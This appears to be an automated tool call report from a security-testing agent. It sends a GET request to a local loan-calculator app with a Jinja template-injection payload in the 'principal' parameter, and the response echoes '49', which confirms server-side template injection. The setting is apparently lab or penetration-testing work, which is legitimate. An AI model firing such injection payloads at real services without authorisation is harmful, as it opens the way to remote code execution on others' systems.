# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-25
- **Identifier**: dict_literal_test_and_term_exp
- **Call ID**: 3JDf7okmaJtybRcyRJKPWxrYMaw

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: "no"
method: GET
query-params: 'principal={%print(''%(a)s'' % {''a'': 7*7})%}&payment=212.47&term=60'
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (361 bytes):
GET /total_loan_payments?principal=%7B%25print%28%27%25%28a%29s%27+%25+%7B%27a%27%3A+7%2A7%7D%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 107ns, connect: 260.912µs, server: 10.002517ms, total: 11.366114ms
[info] response: HTTP/1.1 200 OK (body size: 133)
[info] response packet [size:376] saved to /home/djx/yakit-projects/temp/http-response-2548771427.txt
[info] response packet (376 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 08:06:34 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 133


        { "loan_principal": "49" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
        
``````````

## STDERR

(empty)
